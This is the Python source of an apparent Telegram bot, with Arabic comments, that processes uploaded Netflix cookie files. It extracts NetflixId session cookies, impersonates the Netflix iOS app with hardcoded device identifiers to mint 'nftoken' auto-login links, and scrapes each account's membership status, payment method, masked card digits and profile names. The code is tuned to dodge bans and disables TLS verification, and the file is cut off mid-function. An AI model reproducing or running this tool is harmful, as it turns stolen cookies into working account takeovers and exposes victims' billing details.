import os
import re
import json
import zipfile
import html
import time
import threading
import asyncio
import requests
from datetime import datetime
from io import BytesIO

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters

import urllib3
from urllib3.util.retry import Retry
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ======================== FAST SESSION (إعادة استخدام اتصال TLS) ========================
# الحل الأسرع والأأمن: نفس عدد الطلبات بالظبط على نتفليكس (مفيش أي حمل إضافي = مفيش خطر حظر)،
# بس بنعيد استخدام نفس اتصال الـ TLS بدل ما نفتح اتصال جديد (TCP + TLS handshake)
# مع كل requests.Session() جديدة. ده اللي كان بياكل ~0.3 ثانية من كل حساب.
# ملاحظة: الحل ده لا يلمس دالة الفحص get_account_info ولا يغيّر أي منطق.
from requests.adapters import HTTPAdapter

_FAST_ADAPTER = HTTPAdapter(
    pool_connections=16, pool_maxsize=16, pool_block=False,
    # retry واحد خفيف: لو سيرفر نتفليكس قفل اتصال قديم في الكاش (keep-alive) منعيدش الطلب يفشل
    max_retries=Retry(total=1, connect=1, read=1, redirect=0, status=0, backoff_factor=0.2),
)

class _KeepAliveSession(requests.Session):
    def __init__(self):
        super().__init__()
        for _prefix in ("https://", "http://"):
            self.adapters[_prefix] = _FAST_ADAPTER

    def close(self):
        # الاتصالات مشتركة بين كل الجلسات → لو قفلناها هنرجع لأول نقطة
        pass

requests.Session = _KeepAliveSession
requests.sessions.Session = _KeepAliveSession

# ======================== BOT TOKEN ========================
# Railway / أي استضافة: حط التوكن في Variables باسم BOT_TOKEN (مش في الكود)
#   Railway → Variables → New Variable → BOT_TOKEN = 123456:ABC...
# محليًا (PowerShell):  $env:BOT_TOKEN="123456:ABC..."; python main.py
BOT_TOKEN = (os.environ.get("BOT_TOKEN") or "").strip()

if not BOT_TOKEN:
    print("ERROR: BOT_TOKEN not found!")
    print("Set an environment variable named BOT_TOKEN.")
    print('Local (PowerShell): $env:BOT_TOKEN="123456:ABC..."; python main.py')
    raise SystemExit(1)

# ======================== SETTINGS ========================
REQUEST_TIMEOUT = 15

# ======================== BLACKLISTS ========================
LANGUAGES_BLACKLIST = {
    'english', 'spanish', 'french', 'german', 'italian', 'portuguese', 'dutch',
    'polish', 'turkish', 'russian', 'arabic', 'hebrew', 'greek', 'romanian',
    'hungarian', 'czech', 'vietnamese', 'indonesian', 'malay', 'ukrainian',
    'croatian', 'swedish', 'norwegian', 'danish', 'finnish', 'japanese',
    'korean', 'chinese', 'thai', 'hindi', 'bengali', 'tamil', 'telugu',
    'español', 'português', 'français', 'svenska', 'norsk bokmål', 'suomi',
    'dansk', 'nederlands', 'deutsch', '日本語', 'italiano', '中文', '한국어',
    'العربية', 'polski', 'türkçe', 'limba română', 'română', 'ελληνικά',
    'bahasa indonesia', 'magyar', 'čeština', 'liên việt', 'tiếng việt', 'עברית',
    'melayu', 'bahasa melayu', 'русский', 'hrvatski', 'українська', 'filipino',
    'ไทย', 'हिन्दी',
    'الفرنسية', 'الإنجليزية', 'الإسبانية', 'الألمانية', 'الإيطالية',
    'البرتغالية', 'الروسية', 'التركية', 'الهندية', 'اليابانية', 'الكورية', 'الصينية',
}

UI_TRANSLATIONS_BLACKLIST = {
    'manage profiles', 'manage profile', 'manage',
    'edit profile', 'edit profiles', 'edit',
    'add profile', 'add a profile', 'add new profile', 'add new',
    'create profile', 'create',
    'delete profile', 'delete', 'remove profile', 'remove',
    'switch profile', 'switch profiles', 'switch',
    'see all', 'show all', 'view all', 'load more', 'see more', 'show more',
    'sign in', 'sign out', 'signin', 'signout', 'login', 'logout',
    'register', 'home', 'menu', 'help', 'support', 'contact',
    'profiles', 'profile', 'account', 'settings',
    'netflix', 'name', 'username', 'email',
    'done', 'cancel', 'save', 'close', 'back', 'next', 'previous',
    'administrar perfiles', 'administrar perfil', 'administrar',
    'editar perfil', 'editar perfiles', 'editar',
    'agregar perfil', 'añadir perfil', 'agregar', 'añadir',
    'crear perfil', 'crear', 'eliminar perfil', 'eliminar',
    'cambiar perfil', 'cambiar', 'ver todo', 'ver todos',
    'iniciar sesión', 'cerrar sesión', 'salir', 'cuenta', 'configuración',
    'ayuda', 'soporte', 'contacto', 'perfiles', 'perfil', 'nombre',
    'hecho', 'guardar', 'cerrar', 'atrás', 'siguiente', 'anterior',
    'gerir perfis', 'gerir perfil', 'gerir', 'administrar perfis',
    'adicionar perfil', 'criar perfil', 'criar', 'excluir perfil', 'excluir',
    'trocar perfil', 'trocar', 'ver tudo', 'ver todos',
    'entrar', 'sair', 'conta', 'configurações', 'ajuda', 'suporte', 'contato',
    'perfis', 'perfil', 'nome', 'pronto', 'salvar', 'fechar', 'voltar',
    'gérer les profils', 'gérer le profil', 'gérer',
    'modifier le profil', 'modifier', 'ajouter un profil', 'ajouter',
    'créer un profil', 'créer', 'supprimer le profil', 'supprimer',
    'changer de profil', 'changer', 'voir tout', 'voir tous',
    'se connecter', 'se déconnecter', 'connexion', 'déconnexion',
    'compte', 'paramètres', 'aide', 'assistance', 'contact',
    'profils', 'profil', 'nom', 'terminé', 'enregistrer', 'fermer', 'retour',
    'profil verwalten', 'profile verwalten', 'verwalten',
    'profil bearbeiten', 'bearbeiten', 'profil hinzufügen', 'hinzufügen',
    'profil erstellen', 'erstellen', 'profil löschen', 'löschen',
    'profil wechseln', 'wechseln', 'alle anzeigen', 'alles anzeigen',
    'anmelden', 'abmelden', 'konto', 'einstellungen', 'hilfe', 'support',
    'kontakt', 'profile', 'profil', 'name', 'fertig', 'speichern', 'schließen',
    'zurück', 'weiter',
    'beheer profielen', 'profielen beheren', 'beheren',
    'profiel bewerken', 'bewerken', 'profiel toevoegen', 'toevoegen',
    'profiel aanmaken', 'aanmaken', 'profiel verwijderen', 'verwijderen',
    'profiel wisselen', 'wisselen', 'alles bekijken', 'alles weergeven',
    'inloggen', 'uitloggen', 'account', 'instellingen', 'help', 'ondersteuning',
    'contact', 'profielen', 'profiel', 'naam', 'klaar', 'opslaan', 'sluiten',
    'terug', 'volgende', 'vorige',
    'gestisci profili', 'gestisci profilo', 'gestisci',
    'modifica profilo', 'modifica', 'aggiungi profilo', 'aggiungi',
    'crea profilo', 'crea', 'elimina profilo', 'elimina',
    'cambia profilo', 'cambia', 'vedi tutto', 'vedi tutti',
    'accedi', 'esci', 'account', 'impostazioni', 'aiuto', 'supporto',
    'contatti', 'profili', 'profilo', 'nome', 'fatto', 'salva', 'chiudi',
    'indietro', 'avanti', 'precedente',
    'zarządzaj profilami', 'zarządzaj profilem', 'zarządzaj',
    'edytuj profil', 'edytuj', 'dodaj profil', 'dodaj',
    'utwórz profil', 'utwórz', 'usuń profil', 'usuń',
    'przełącz profil', 'przełącz', 'zobacz wszystko', 'pokaż wszystko',
    'zaloguj się', 'wyloguj się', 'konto', 'ustawienia', 'pomoc', 'wsparcie',
    'kontakt', 'profile', 'profil', 'nazwa', 'gotowe', 'zapisz', 'zamknij',
    'wstecz', 'dalej', 'poprzedni',
    'profilleri yönet', 'profili yönet', 'yönet',
    'profili düzenle', 'düzenle', 'profil ekle', 'ekle',
    'profil oluştur', 'oluştur', 'profili sil', 'sil',
    'profil değiştir', 'değiştir', 'tümünü gör', 'tümünü göster',
    'giriş yap', 'çıkış yap', 'hesap', 'ayarlar', 'yardım', 'destek',
    'iletişim', 'profiller', 'profil', 'isim', 'ad', 'tamam', 'kaydet', 'kapat',
    'geri', 'ileri', 'önceki',
    'управление профилями', 'управление профилем', 'управление',
    'изменить профиль', 'изменить', 'добавить профиль', 'добавить',
    'создать профиль', 'создать', 'удалить профиль', 'удалить',
    'сменить профиль', 'сменить', 'посмотреть все', 'показать все',
    'войти', 'выйти', 'аккаунт', 'настройки', 'помощь', 'поддержка',
    'контакт', 'профили', 'профиль', 'имя', 'готово', 'сохранить', 'закрыть',
    'назад', 'далее', 'предыдущий',
    'управління профілями', 'управління профілем', 'управління',
    'редагувати профіль', 'редагувати', 'додати профіль', 'додати',
    'створити профіль', 'створити', 'видалити профіль', 'видалити',
    'змінити профіль', 'змінити', 'переглянути все', 'показати все',
    'увійти', 'вийти', 'обліковий запис', 'налаштування', 'допомога', 'підтримка',
    'контакт', 'профілі', 'профіль', "ім'я", 'готово', 'зберегти', 'закрити',
    'назад', 'далі', 'попередній',
    'upravljanje profilima', 'upravljanje profilom', 'upravljanje',
    'uredi profil', 'uredi', 'dodaj profil', 'dodaj',
    'stvori profil', 'stvori', 'izbriši profil', 'izbriši',
    'promijeni profil', 'promijeni', 'vidi sve', 'prikaži sve',
    'prijavi se', 'odjavi se', 'račun', 'postavke', 'pomoć', 'podrška',
    'kontakt', 'profili', 'profil', 'ime', 'gotovo', 'spremi', 'zatvori',
    'natrag', 'naprijed', 'prethodno',
    'إدارة الملفات الشخصية', 'إدارة الملفات', 'إدارة الملف', 'إدارة',
    'تعديل الملف الشخصي', 'تعديل الملف', 'تعديل',
    'إضافة ملف شخصي', 'إضافة ملف', 'إضافة',
    'إنشاء ملف شخصي', 'إنشاء',
    'حذف الملف الشخصي', 'حذف',
    'تبديل الملف الشخصي', 'تبديل',
    'عرض الكل', 'إظهار الكل',
    'تسجيل الدخول', 'تسجيل الخروج', 'خروج', 'حسابي', 'الإعدادات',
    'مساعدة', 'الدعم', 'اتصل بنا', 'الملفات الشخصية', 'الملف الشخصي',
    'الاسم', 'تم', 'حفظ', 'إغلاق', 'رجوع', 'التالي', 'السابق',
}

# ======================== NFToken ========================
def create_nftoken_link(netflix_id):
    if not netflix_id: return None
    url = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
    params = {
        "appVersion": "15.48.1", "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"false","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
        "device_type": "NFAPPL-02-", "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
        "idiom": "phone", "iosVersion": "15.8.5", "isTablet": "false", "languages": "en-US", "locale": "en-US", "maxDeviceWidth": "375", "model": "saget", "modelType": "IPHONE8-1", "odpAware": "true", "path": '["account","token","default"]', "pathFormat": "graph", "pixelDensity": "2.0", "progressive": "false", "responseFormat": "json",
    }
    headers = {
        "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)", "x-netflix.request.attempt": "1", "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE", "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE", "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}', "x-netflix.context.app-version": "15.48.1", "x-netflix.argo.translated": "true", "x-netflix.context.form-factor": "phone", "x-netflix.context.sdk-version": "2012.4", "x-netflix.client.appversion": "15.48.1", "x-netflix.context.max-device-width": "375", "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053", "x-netflix.client.type": "argo", "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200", "x-netflix.context.locales": "en-US", "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3", "x-netflix.client.iosversion": "15.8.5", "accept-language": "en-US;q=1", "x-netflix.argo.abtests": "", "x-netflix.context.os-version": "15.8.5", "x-netflix.request.client.context": '{"appState":"foreground"}', "x-netflix.context.ui-flavor": "argo", "x-netflix.argo.nfnsm": "9", "x-netflix.context.pixel-density": "2.0", "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3", "x-netflix.request.client.timezoneid": "Asia/Dhaka", "Cookie": f"NetflixId={netflix_id}",
    }
    try:
        resp = requests.get(url, params=params, headers=headers, timeout=REQUEST_TIMEOUT, verify=False)
        if resp.status_code == 200:
            data = resp.json()
            return data.get("value", {}).get("account", {}).get("token", {}).get("default", {}).get("token")
    except:
        pass
    return None

def create_pc_link(token):
    return f"https://netflix.com/?nftoken={token}" if token else None

def create_mobile_link(token):
    return f"https://netflix.com/unsupported?nftoken={token}" if token else None

# ======================== HELPERS ========================
def decode_value(value):
    if value is None: return None
    cleaned = html.unescape(str(value))
    cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), cleaned)
    cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)), cleaned)
    cleaned = re.sub(r"\s+", " ", cleaned).strip()
    return cleaned or None

def country_to_flag(code):
    if not code: return ""
    code = code.strip().upper()
    return "".join(chr(127397 + ord(ch)) for ch in code) if len(code) == 2 and code.isalpha() else ""

def format_date(value):
    if not value: return "Unknown"
    value_str = str(value).strip()
    iso_match = re.match(r'^(\d{4})-(\d{2})-(\d{2})', value_str)
    if iso_match:
        try:
            year, month, day = iso_match.groups()
            return datetime(int(year), int(month), int(day)).strftime("%B %d, %Y")
        except: pass
    if value_str.isdigit() and len(value_str) >= 10:
        try:
            ts = int(value_str)
            if len(value_str) == 13: ts = ts / 1000
            dt = datetime.fromtimestamp(ts)
            if 2000 <= dt.year <= 2100: return dt.strftime("%B %d, %Y")
        except: pass
    return value_str

def parse_member_since(value):
    if not value: return "Unknown"
    value_str = str(value).strip()
    iso_match = re.match(r'^(\d{4})-(\d{2})-(\d{2})', value_str)
    if iso_match:
        try:
            year, month, day = iso_match.groups()
            return datetime(int(year), int(month), int(day)).strftime("%B %Y")
        except: pass
    return value_str

def format_member_since(value):
    return parse_member_since(value) if value else "Unknown"

def format_membership_status(status):
    if not status: return "Active"
    status_lower = status.lower()
    if "current_member" in status_lower: return "Active"
    elif "former_member" in status_lower: return "Expired"
    elif "cancelled" in status_lower: return "Cancelled"
    elif "expired" in status_lower: return "Expired"
    elif "on_hold" in status_lower: return "Hold"
    elif "past_due" in status_lower: return "Hold"
    else: return status.title()

# ======================== PAYMENT DETECTION ========================
def detect_payment_failed(html_content, graphql_response=""):
    if not html_content and not graphql_response: return False, "No content"
    html_lower = (html_content or "").lower()
    gql_lower = (graphql_response or "").lower()
    if '"holdstatus":true' in html_lower or '"holdstatus": true' in html_lower: return True, "holdStatus=true"
    if '"membershipstatus":"onhold"' in html_lower or '"membershipstatus": "onhold"' in html_lower: return True, "membershipStatus=OnHold"
    if '"membershipstatus":"pastdue"' in html_lower or '"membershipstatus": "pastdue"' in html_lower: return True, "membershipStatus=PastDue"
    
    signs = ["update your payment information to continue", "we were unable to process your last payment", "please update your payment information", "your payment was declined", "there was a problem with your payment", "problem with your last payment", "unable to process your last payment"]
    for sign in signs:
        if sign in html_lower: return True, f"HTML text: {sign[:30]}"
    
    if 'update_payment_method' in html_lower: return True, "testId=UPDATE_PAYMENT_METHOD"
    if 'clcspaymentfailurebannerview' in gql_lower: return True, "GraphQL: clcsPaymentFailureBannerView"
    if 'payment_failure_interstitial' in gql_lower or 'payment_failure_interstitial' in html_lower: return True, "payment_failure_interstitial"
    
    ui_signs = ['data-uia="payment-', 'data-uia="update-payment', 'aria-label="update payment', 'class="payment-failure', 'class="payment-failed']
    for sign in ui_signs:
        if sign in html_lower: return True, f"UI: {sign[:30]}"
    return False, "No payment failure detected"

# ======================== COOKIE EXTRACTION ========================
def extract_all_cookies_from_file(content):
    accounts = []
    if not content or not content.strip(): return accounts
    seen_ids = set()          # بدل البحث الخطي O(n²) — بقى O(1)
    pattern = r'(?<![A-Za-z])NetflixId[=\t\s]+([^\s\n\t;]+)'
    for match in re.finditer(pattern, content):
        nf_value = match.group(1).strip('"')
        if nf_value in seen_ids: continue
        seen_ids.add(nf_value)
        cookies = {'NetflixId': nf_value}
        start = match.start()
        nearby_text = content[start:start + 500]
        snf_match = re.search(r'SecureNetflixId[=\t\s]+([^\s\n\t;]+)', nearby_text)
        if snf_match: cookies['SecureNetflixId'] = snf_match.group(1).strip('"')
        accounts.append({"cookies": cookies, "raw": f"account_{len(accounts)+1}"})
    
    if not accounts:
        netscape_cookies = {}
        for line in content.split('\n'):
            line = line.strip()
            if not line or line.startswith('#'): continue
            parts = line.split('\t')
            if len(parts) >= 7:
                name, value = parts[5], parts[6]
                if name == 'NetflixId': netscape_cookies['NetflixId'] = value
                elif name == 'SecureNetflixId': netscape_cookies['SecureNetflixId'] = value
        if netscape_cookies.get('NetflixId'): accounts.append({"cookies": netscape_cookies, "raw": "netscape_format"})
    
    if not accounts:
        parts = re.split(r'(?=(?<![A-Za-z])NetflixId[=\t])', content)
        for part in parts:
            if not part.strip(): continue
            cookies = {}
            nf_match = re.search(r'(?<![A-Za-z])NetflixId[=\t]+([^\s\n\t;]+)', part)
            if nf_match: cookies["NetflixId"] = nf_match.group(1).strip('"')
            snf_match = re.search(r'SecureNetflixId[=\t]+([^\s\n\t;]+)', part)
            if snf_match: cookies["SecureNetflixId"] = snf_match.group(1).strip('"')
            if cookies.get("NetflixId"):
                if cookies['NetflixId'] not in seen_ids:
                    seen_ids.add(cookies['NetflixId'])
                    accounts.append({"cookies": cookies, "raw": part[:200]})
    return accounts

# ======================== EXTRACT PAYMENT METHOD ========================
def extract_payment_method(html_content):
    masked_card_match = re.search(r'[*•]{3,}\s*(\d{4})', html_content)
    if masked_card_match: return f"Card ending in {masked_card_match.group(1)}"
    known_methods = ['PayPal', 'Visa', 'Mastercard', 'American Express', 'Amex', 'Discover', 'Gift Card', 'Mobile', 'Direct Debit', 'Prepaid', 'iTunes', 'Google Play', 'Bank Transfer', 'Sofort', 'IDEAL', 'Giropay', 'OVO']
    for method in known_methods:
        if re.search(r'\b' + re.escape(method) + r'\b', html_content, re.IGNORECASE): return method
    return None

# ======================== PROFILE EXTRACTION ========================
def clean_profile_name(name):
    if not name: return None
    cleaned = str(name)
    # فك escapes بايثون/JS الأول (زي \x26Ccedil\x3B) وبعدين HTML entities
    cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)), cleaned)
    cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), cleaned)
    cleaned = html.unescape(cleaned)
    if "&" in cleaned:
        cleaned = html.unescape(cleaned)
    cleaned = re.sub(r"\s+", " ", cleaned).strip()
    return cleaned or None

def is_valid_profile_name(name):
    if not name: return False
    name_clean = clean_profile_name(name)
    if not name_clean: return False
    name_lower = name_clean.lower().strip()
    if name_lower in LANGUAGES_BLACKLIST or name_lower in UI_TRANSLATIONS_BLACKLIST: return False
    if len(name_clean) < 1 or len(name_clean) > 40 or name_clean.isdigit(): return False
    return True

def extract_profiles_from_html(html_content):
    profiles = []
    profiles_match = re.search(r'"profiles"\s*:\s*\[(.*?)\](?=\s*[,\}])', html_content, re.DOTALL)
    if profiles_match:
        profiles_data = profiles_match.group(1)
        if any(key in profiles_data for key in ['profileId', 'profileGuid', 'avatar', 'avatarUrl']):
            for name in re.findall(r'"name"\s*:\s*"([^"]+)"', profiles_data):
                decoded = clean_profile_name(name)
                if is_valid_profile_name(decoded) and decoded not in profiles: profiles.append(decoded)
    if not profiles:
        for match in re.finditer(r'"profileName"\s*:\s*"([^"]+)"', html_content):
            pname = clean_profile_name(match.group(1))
            if is_valid_profile_name(pname) and pname not in profiles: profiles.append(pname)
    return list(dict.fromkeys(profiles)) if profiles else []

def extract_profiles_from_entities(html_content):
    """استخراج أسماء البروفايلات من كائنات {"__typename":"Profile", ..., "name":"..."}
    الموجودة في صفحة /account/membership نفسها اللي دالة الفحص بينزّلها بالفعل.
    الطريقة دي بتجيب كل الأسماء (مش اسم واحد زي profileName) وبصفر طلبات إضافية."""
    if not html_content: return []
    names = []
    for match in re.finditer(r'"__typename"\s*:\s*"Profile"', html_content):
        window = html_content[match.start():match.start() + 1200]
        nm = re.search(r'"name"\s*:\s*"((?:[^"\\]|\\.)*)"', window)
        if not nm: continue
        cleaned = clean_profile_name(nm.group(1))
        if is_valid_profile_name(cleaned): names.append(cleaned)
    return _dedupe_names(names)

def profiles_from_membership_html(html_text):
    """لو صفحة الحساب فيها الأسماء كاملة → نرجّعها من غير أي طلب شبكة."""
    if not html_text: return None
    names = extract_profiles_from_entities(html_text)
    if not names: return None
    return {"names": names, "count": len(names), "source": "membership:__typename"}

def fetch_profiles_from_graphql(session):
    url = "https://www.netflix.com/graphql"
    headers = {
        "accept": "*/*",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json",
        "origin": "https://www.netflix.com",
        "referer": "https://www.netflix.com/account/profiles",
        "x-netflix.context.operation-name": "AccountProfilesPage",
        "x-netflix.request.originating.url": "https://www.netflix.com/account/profiles",
    }
    body = {
        "operationName": "AccountProfilesPage",
        "variables": {},
        "extensions": {
            "persistedQuery": {
                "id": "a0b3b5a4-5d0b-4a7f-8e3a-1a2b3c4d5e6f",
                "version": 102
            }
        }
    }
    try:
        resp = session.post(url, json=body, headers=headers, timeout=REQUEST_TIMEOUT, verify=False)
        if resp.status_code == 200:
            data = resp.json()
            profiles = []
            def _find_profiles(obj):
                if isinstance(obj, dict):
                    if "profileId" in obj or "profileGuid" in obj:
                        if "name" in obj:
                            val = clean_profile_name(obj["name"])
                            if is_valid_profile_name(val) and val not in profiles:
                                profiles.append(val)
                    for v in obj.values():
                        _find_profiles(v)
                elif isinstance(obj, list):
                    for item in obj:
                        _find_profiles(item)
            _find_profiles(data)
            return profiles
    except:
        pass
    return []

# ======================== PROFILE FETCH - MULTI STRATEGY ========================
# ⚠️ هذا القسم إضافي بالكامل. لا يعدّل ولا يتداخل مع دالة الفحص get_account_info نهائيًا.
#    كل ما فيه يُستدعى *بعد* انتهاء الفحص عبر enrich_profiles()

PROFILE_FETCH_MODE = "merge"      # fast | merge | deep
PROFILE_ENRICH_ALWAYS = True      # True = يجرّب كل الأساليب على كل حساب (مهم جدًا)
PROFILE_MAX_EXPECTED = 5          # أقصى عدد بروفايلات في نتفليكس — عنده نوقف بدري
PROFILE_TIMEOUT = 6               # مهلة أقصر لطلبات البروفايلات (بتوفر وقت كبير)
SCAN_WORKERS = 1                  # 1 = حساب واحد في المرة (زي الطبيعي، بدون خطر حظر) — زوّدها لو عايز توازي
TOKEN_PARALLEL = True             # رابط الدخول بيتجاب بالتوازي مع البروفايلات (نفس عدد الطلبات، أسرع)

PROFILE_FETCH_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
}

# مفاتيح العدد الحقيقي للبروفايلات (وليس حد الحساب maxProfiles)
PROFILE_COUNT_KEYS = ("profileCount", "numberOfProfiles", "totalProfiles", "activeProfileCount")

def _dedupe_names(names):
    seen, out = set(), []
    for n in names:
        if not n: continue
        cleaned = clean_profile_name(n)
        if not cleaned: continue
        key = cleaned.strip().casefold()
        if key in seen: continue
        seen.add(key)
        out.append(cleaned.strip())
    return out

def _extract_balanced_arrays(text, key):
    """أسلوب 1: استخراج مصفوفة JSON كاملة بعد "key": مع دعم الأقواس المتداخلة والنصوص"""
    if not text: return []
    arrays = []
    pattern = re.compile(r'"' + re.escape(key) + r'"\s*:\s*\[')
    for m in pattern.finditer(text):
        start = m.end() - 1
        depth, in_str, escaped = 0, False, False
        for i in range(start, len(text)):
            ch = text[i]
            if in_str:
                if escaped: escaped = False
                elif ch == "\\": escaped = True
                elif ch == '"': in_str = False
                continue
            if ch == '"': in_str = True
            elif ch == "[": depth += 1
            elif ch == "]":
                depth -= 1
                if depth == 0:
                    arrays.append(text[start:i + 1])
                    break
    return arrays

def _walk_profile_names(node, out):
    if isinstance(node, dict):
        has_id = any(k in node for k in ("profileId", "profileGuid", "avatar", "avatarUrl", "isKids"))
        name = node.get("name")
        if has_id and isinstance(name, str):
            cleaned = clean_profile_name(name)
            if is_valid_profile_name(cleaned): out.append(cleaned)
        for v in node.values(): _walk_profile_names(v, out)
    elif isinstance(node, list):
        for item in node: _walk_profile_names(item, out)

def _names_from_array_blob(blob):
    """أسلوب 2: تحليل المصفوفة كـ JSON، ولو فشلت نرجع لتحليل الكائنات نصيًا"""
    names = []
    try:
        _walk_profile_names(json.loads(blob), names)
    except Exception:
        pass
    if not names:
        for obj_str in re.findall(r"\{[^{}]*\}", blob):
            if not any(k in obj_str for k in ("profileId", "profileGuid", "avatar")):
                continue
            nm = re.search(r'"name"\s*:\s*"([^"]+)"', obj_str)
            if nm:
                cleaned = clean_profile_name(nm.group(1))
                if is_valid_profile_name(cleaned): names.append(cleaned)
    return names

def _fix_js_escapes(blob):
    """تحويل escapes زي \\xHH (غير صالحة في JSON) إلى الحرف الفعلي قبل json.loads"""
    return re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)), blob)

def _extract_json_objects(text, key):
    """أسلوب: استخراج كائن JSON كامل بعد "key": أو key = (JS) — لقراءة reactContext"""
    if not text: return []
    objs = []
    for m in re.finditer(r'"?' + re.escape(key) + r'"?\s*[=:]\s*\{', text):
        start = m.end() - 1
        depth, in_str, escaped = 0, False, False
        for i in range(start, len(text)):
            ch = text[i]
            if in_str:
                if escaped: escaped = False
                elif ch == "\\": escaped = True
                elif ch == '"': in_str = False
                continue
            if ch == '"': in_str = True
            elif ch == "{": depth += 1
            elif ch == "}":
                depth -= 1
                if depth == 0:
                    objs.append(text[start:i + 1])
                    break
    return objs

def _scan_profile_pairs(text):
    """أسلوب: البحث عن أي كائن فيه profileId/profileGuid ومعاه name"""
    names = []
    for obj_str in re.findall(r'\{[^{}]*"(?:profileId|profileGuid)"[^{}]*\}', text or ""):
        nm = re.search(r'"name"\s*:\s*"((?:[^"\\]|\\.)*)"', obj_str)
        if nm:
            cleaned = clean_profile_name(nm.group(1))
            if is_valid_profile_name(cleaned): names.append(cleaned)
    return names

def _strategy_react_context(session, url, label):
    """أسلوب: قراءة netflix.reactContext كاملًا كـ JSON واستخراج كل البروفايلات منه"""
    try:
        resp = session.get(url, headers=PROFILE_FETCH_HEADERS, timeout=PROFILE_TIMEOUT, verify=False, allow_redirects=True)
    except Exception:
        return None
    if resp.status_code != 200 or not resp.text: return None
    text = resp.text
    names = []
    for blob in _extract_json_objects(text, "reactContext"):
        for candidate in (blob, _fix_js_escapes(blob)):
            try:
                _walk_profile_names(json.loads(candidate), names)
                break
            except Exception:
                pass
    for blob in _extract_balanced_arrays(text, "profiles"):
        names.extend(_names_from_array_blob(blob))
    if not names:
        names.extend(_scan_profile_pairs(text))
    if not names:
        for raw in re.findall(r'"profileName"\s*:\s*"((?:[^"\\]|\\.)*)"', text):
            cleaned = clean_profile_name(raw)
            if is_valid_profile_name(cleaned): names.append(cleaned)
    count = _reported_profile_count(text)
    if not names and not count: return None
    return {"names": _dedupe_names(names), "count": count, "source": label}

def _dom_names(text):
    """استخراج أسماء البروفايلات من عناصر HTML نفسها"""
    names = []
    patterns = [
        r'data-uia="profile-name"[^>]*>([^<]{1,60})<',
        r'class="[^"]*profile-name[^"]*"[^>]*>([^<]{1,60})<',
        r'data-uia="profile-card"[^>]*aria-label="([^"]{1,40})"',
        r'aria-label="([^"]{1,40})"[^>]*data-uia="profile-card"',
        r'data-uia="profile-avatar"[^>]*alt="([^"]{1,40})"',
        r'<img[^>]*alt="([^"]{1,40})"[^>]*profile',
    ]
    for pat in patterns:
        for raw in re.findall(pat, text or "", flags=re.IGNORECASE):
            cleaned = clean_profile_name(html.unescape(raw))
            if is_valid_profile_name(cleaned): names.append(cleaned)
    return names

PROFILE_GATE_URLS = [
    "https://www.netflix.com/switchprofile",
    "https://www.netflix.com/browse",
]

def _strategy_profile_gate(session):
    """أسلوب: صفحة 'مين بيتفرج؟' (switchprofile) — الوحيدة اللي بترجّع كل البروفايلات
    ملاحظة: نتفليكس بتقدّم الصفحة دي بشكل متقطّع، فبنعيد المحاولة."""
    for url in PROFILE_GATE_URLS:
        for _attempt in range(1):
            try:
                resp = session.get(url, headers=PROFILE_FETCH_HEADERS, timeout=PROFILE_TIMEOUT, verify=False, allow_redirects=True)
            except Exception:
                break
            if resp.status_code != 200 or not resp.text:
                break
            text = resp.text
            names = []
            for raw in re.findall(r'"profileName"\s*:\s*"((?:[^"\\]|\\.)*)"', text):
                cleaned = clean_profile_name(raw)
                if is_valid_profile_name(cleaned): names.append(cleaned)
            names = _dedupe_names(names)
            if names:
                tag = url.rstrip("/").rsplit("/", 1)[-1] or "root"
                return {"names": names, "count": len(names), "source": f"gate:{tag}"}
            time.sleep(0.15)
    return None

def _strategy_html_dom(session, url, label):
    """أسلوب: قراءة الأسماء من عناصر الصفحة نفسها (data-uia / class / alt)"""
    try:
